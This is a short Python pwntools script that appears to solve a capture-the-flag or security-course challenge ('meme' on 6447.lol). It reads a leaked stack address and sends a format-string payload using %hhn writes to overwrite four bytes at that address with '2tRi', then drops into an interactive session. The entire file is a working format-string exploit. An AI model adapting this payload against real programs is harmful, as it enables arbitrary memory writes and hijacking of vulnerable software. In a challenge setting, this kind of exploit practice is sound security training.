from pwn import *

host = "6447.lol"
port = "4003"
local = "./meme"

# p = remote(host, port)
p = process(local)

p.recvuntil(b'at ')

ext = p.recvline().strip()
leak = int(ext, 16)

log.info(f"{ext}")
log.info(f"{leak}")


# 2tRi
# 3 * 11 + 12 = 45 ~ 48 bytes
stack_ptr = 8 + 6
fmt = f"%{0x32}c%{stack_ptr}$hhn"
fmt += f"%{0x74 - 0x32}c%{stack_ptr + 1}$hhn"
fmt += f"%{(0x52 - 0x74) & 0xff}c%{stack_ptr + 2}$hhn"
fmt += f"%{(0x69 - 0x52) & 0xff}c%{stack_ptr + 3}$hhn"
print(fmt)
payload = fmt.ljust(48).encode()
fmt_dest = p64(leak) + p64(leak + 1) + p64(leak + 2) + p64(leak + 3)
print(fmt_dest)
payload += fmt_dest
print(payload)

p.sendline(payload)

p.interactive()

